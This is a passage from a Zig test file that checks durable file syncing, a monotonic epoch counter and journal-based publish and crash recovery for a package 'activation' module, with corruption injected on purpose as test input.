    defer activation.sync_observer = null;

    const file_a = try std.fmt.allocPrintSentinel(alloc, "{s}/a.txt", .{root}, 0);
    defer alloc.free(file_a);
    const file_b = try std.fmt.allocPrintSentinel(alloc, "{s}/b.txt", .{root}, 0);
    defer alloc.free(file_b);
    Observer.reset();
    try activation.writeFileDurable(alloc, io, file_a, "alpha");
    try std.testing.expectEqual(@as(usize, 2), Observer.count);
    try std.testing.expectEqual(activation.SyncKind.file, Observer.kinds[0]);
    try std.testing.expectEqual(activation.SyncKind.dir, Observer.kinds[1]);
    try std.testing.expectEqual(expected_method, Observer.methods[0]);
    try std.testing.expectEqual(expected_method, Observer.methods[1]);

    Observer.reset();
    try activation.moveDurable(alloc, file_a, file_b);
    try std.testing.expectEqual(@as(usize, 1), Observer.count);
    try std.testing.expectEqual(activation.SyncKind.dir, Observer.kinds[0]);
    try std.testing.expectEqual(expected_method, Observer.methods[0]);

    const dir_a = try std.fmt.allocPrintSentinel(alloc, "{s}/dir_a", .{root}, 0);
    defer alloc.free(dir_a);
    const dir_b = try std.fmt.allocPrintSentinel(alloc, "{s}/dir_b", .{root}, 0);
    defer alloc.free(dir_b);
    try cwd.createDirPath(io, dir_a);
    try cwd.createDirPath(io, dir_b);
    Observer.reset();
    try activation.exchangeDurable(alloc, dir_a, dir_b);
    try std.testing.expectEqual(@as(usize, 3), Observer.count);
    try std.testing.expectEqual(activation.SyncKind.dir, Observer.kinds[0]);
    try std.testing.expectEqual(activation.SyncKind.dir, Observer.kinds[1]);
    try std.testing.expectEqual(activation.SyncKind.dir, Observer.kinds[2]);
    try std.testing.expectEqual(expected_method, Observer.methods[0]);
    try std.testing.expectEqual(expected_method, Observer.methods[1]);
    try std.testing.expectEqual(expected_method, Observer.methods[2]);

    activation.sync_observer = null;

    // 2. Verify monotonic epoch behavior.
    const epoch_dir = try std.fmt.allocPrint(alloc, "{s}/epoch_test", .{root});
    defer alloc.free(epoch_dir);
    try std.testing.expectEqual(@as(u64, 0), try activation.readEpoch(alloc, io, epoch_dir));
    try cwd.createDirPath(io, epoch_dir);
    try std.testing.expectEqual(@as(u64, 0), try activation.readEpoch(alloc, io, epoch_dir));
    try activation.writeEpochDurable(alloc, io, epoch_dir, 1);
    try std.testing.expectEqual(@as(u64, 1), try activation.readEpoch(alloc, io, epoch_dir));
    try activation.writeEpochDurable(alloc, io, epoch_dir, 3);
    try std.testing.expectEqual(@as(u64, 3), try activation.readEpoch(alloc, io, epoch_dir));
    try activation.writeEpochDurable(alloc, io, epoch_dir, 2);
    try std.testing.expectEqual(@as(u64, 3), try activation.readEpoch(alloc, io, epoch_dir));

    const bad_epoch = try std.fmt.allocPrint(alloc, "{s}/epoch", .{epoch_dir});
    defer alloc.free(bad_epoch);
    try cwd.writeFile(io, .{ .sub_path = bad_epoch, .data = "corrupt\n" });
    try std.testing.expectError(error.InvalidEpoch, activation.readEpoch(alloc, io, epoch_dir));
    try std.testing.expectError(error.InvalidEpoch, activation.writeEpochDurable(alloc, io, epoch_dir, 99));
    const still_bad = try cwd.readFileAlloc(io, bad_epoch, alloc, .limited(64));
    defer alloc.free(still_bad);
    try std.testing.expectEqualStrings("corrupt\n", still_bad);

    // 3. Verify unified journal publish + recovery (pre-exchange, valid post-exchange, corrupt post-exchange).
    const hist = try std.fmt.allocPrint(alloc, "{s}/hist", .{root});
    defer alloc.free(hist);
    const live_dir = try std.fmt.allocPrint(alloc, "{s}/live", .{root});
    defer alloc.free(live_dir);
    const ext_lock = try std.fmt.allocPrint(alloc, "{s}/ext.lock", .{root});
    defer alloc.free(ext_lock);
    try cwd.createDirPath(io, hist);
    try cwd.createDirPath(io, live_dir);

    const cfg: activation.JournalConfig = .{
        .history_dir = hist,
        .live_dir = live_dir,
        .marker_name = ".marker",
        .external_target = ext_lock,
    };

    const Helpers = struct {
        fn abort() anyerror!void {
            return error.SimulatedCrash;
        }
        fn verify(ctx: *anyopaque, target_live: []const u8, payload: []const u8) anyerror!void {
            const alloc_ptr: *const std.mem.Allocator = @ptrCast(@alignCast(ctx));
            const a = alloc_ptr.*;
            const data_p = try std.fmt.allocPrint(a, "{s}/data", .{target_live});
            defer a.free(data_p);
            const got = try std.Io.Dir.cwd().readFileAlloc(std.testing.io, data_p, a, .limited(1024));
            defer a.free(got);
            if (!std.mem.eql(u8, got, payload)) return error.HashMismatch;
        }
        fn writeGen(a: std.mem.Allocator, io_arg: std.Io, dir: []const u8, value: []const u8) !void {
            const m_path = try std.fmt.allocPrint(a, "{s}/.marker", .{dir});
            defer a.free(m_path);
            const d_path = try std.fmt.allocPrint(a, "{s}/data", .{dir});
            defer a.free(d_path);
            try activation.writeFileDurable(a, io_arg, m_path, value);
            try activation.writeFileDurable(a, io_arg, d_path, value);
        }
    };

    var verify_alloc = alloc;
    const verify_ctx: *anyopaque = @ptrCast(&verify_alloc);

    // (a) Clean publish gen1 -> epoch 1.
    const stage1 = try activation.temporary(alloc, hist);
    defer alloc.free(stage1);
    try Helpers.writeGen(alloc, io, stage1, "gen1");
    try activation.publishTransaction(alloc, io, cfg, stage1, "gen1", null, 1, .{});
    try std.testing.expectEqual(@as(u64, 1), try activation.readEpoch(alloc, io, hist));
    const ext1 = try cwd.readFileAlloc(io, ext_lock, alloc, .limited(64));
    defer alloc.free(ext1);
    try std.testing.expectEqualStrings("gen1", ext1);

    // (b) Crash at pending (before exchange): recovery discards pending+journal and preserves gen1.
    const stage2 = try activation.temporary(alloc, hist);
    defer alloc.free(stage2);
    try Helpers.writeGen(alloc, io, stage2, "gen2");
    try std.testing.expectError(
        error.SimulatedCrash,
        activation.publishTransaction(alloc, io, cfg, stage2, "gen2", null, 2, .{ .on_crash_pending = Helpers.abort }),
    );
    try activation.recoverTransaction(alloc, io, cfg, verify_ctx, Helpers.verify);
    try std.testing.expectEqual(@as(u64, 1), try activation.readEpoch(alloc, io, hist));
    const live_data_b = try std.fmt.allocPrint(alloc, "{s}/data", .{live_dir});
    defer alloc.free(live_data_b);
    const got_b = try cwd.readFileAlloc(io, live_data_b, alloc, .limited(64));
    defer alloc.free(got_b);
    try std.testing.expectEqualStrings("gen1", got_b);

    // (c) Crash at exchanged (healthy live): recovery verifies gen2, commits ext_lock, advances epoch to 2.
    try std.testing.expectError(
        error.SimulatedCrash,
        activation.publishTransaction(alloc, io, cfg, stage2, "gen2", null, 2, .{ .on_crash_exchanged = Helpers.abort }),
    );
    try std.testing.expectEqual(@as(u64, 1), try activation.readEpoch(alloc, io, hist));
    try activation.recoverTransaction(alloc, io, cfg, verify_ctx, Helpers.verify);
    try std.testing.expectEqual(@as(u64, 2), try activation.readEpoch(alloc, io, hist));
    const ext2 = try cwd.readFileAlloc(io, ext_lock, alloc, .limited(64));
    defer alloc.free(ext2);
    try std.testing.expectEqualStrings("gen2", ext2);

    // (d) Crash at exchanged (corrupted live): recovery rejects gen3 and restores displaced gen2 + ext_lock.
    const stage3 = try activation.temporary(alloc, hist);
    defer alloc.free(stage3);
    try Helpers.writeGen(alloc, io, stage3, "gen3");
    const prior_lock_file = try std.fmt.allocPrint(alloc, "{s}/prior2.lock", .{hist});
    defer alloc.free(prior_lock_file);
    try activation.writeFileDurable(alloc, io, prior_lock_file, "gen2");
    try std.testing.expectError(
        error.SimulatedCrash,
        activation.publishTransaction(alloc, io, cfg, stage3, "gen3", prior_lock_file, 3, .{ .on_crash_exchanged = Helpers.abort }),
    );
    // Corrupt the exchanged live generation before recovery runs.
    try cwd.writeFile(io, .{ .sub_path = live_data_b, .data = "corrupted" });
    try activation.recoverTransaction(alloc, io, cfg, verify_ctx, Helpers.verify);
    try std.testing.expectEqual(@as(u64, 2), try activation.readEpoch(alloc, io, hist));
    const got_d = try cwd.readFileAlloc(io, live_data_b, alloc, .limited(64));
    defer alloc.free(got_d);
    try std.testing.expectEqualStrings("gen2", got_d);
    const ext_d = try cwd.readFileAlloc(io, ext_lock, alloc, .limited(64));
    defer alloc.free(ext_d);
    try std.testing.expectEqualStrings("gen2", ext_d);
    const journal_path = try std.fmt.allocPrint(alloc, "{s}/journal", .{hist});
    defer alloc.free(journal_path);
    try std.testing.expectError(error.FileNotFound, cwd.statFile(io, journal_path, .{}));

    // (e) Corrupt epoch file makes publishTransaction fail closed without swapping or rewriting epoch.
    const hist_epoch = try std.fmt.allocPrint(alloc, "{s}/epoch", .{hist});
    defer alloc.free(hist_epoch);
    try cwd.writeFile(io, .{ .sub_path = hist_epoch, .data = "broken\n" });
    const stage4 = try activation.temporary(alloc, hist);
    defer alloc.free(stage4);
    try Helpers.writeGen(alloc, io, stage4, "gen4");
    try std.testing.expectError(
        error.InvalidEpoch,
        activation.publishTransaction(alloc, io, cfg, stage4, "gen4", prior_lock_file, 4, .{}),
    );
    const got_e = try cwd.readFileAlloc(io, live_data_b, alloc, .limited(64));
    defer alloc.free(got_e);
    try std.testing.expectEqualStrings("gen2", got_e);
    const ext_e = try cwd.readFileAlloc(io, ext_lock, alloc, .limited(64));
    defer alloc.free(ext_e);
    try std.testing.expectEqualStrings("gen2", ext_e);
    const epoch_e = try cwd.readFileAlloc(io, hist_epoch, alloc, .limited(64));
    defer alloc.free(epoch_e);
    try std.testing.expectEqualStrings("broken\n", epoch_e);
}

test {
    std.testing.refAllDecls(yaml);
    std.testing.refAllDecls(scanner);
    std.testing.refAllDecls(semver);
    std.testing.refAllDecls(adapter);
    std.testing.refAllDecls(license);
    std.testing.refAllDecls(patcher);
    std.testing.refAllDecls(recipe);
    std.testing.refAllDecls(activation);
}
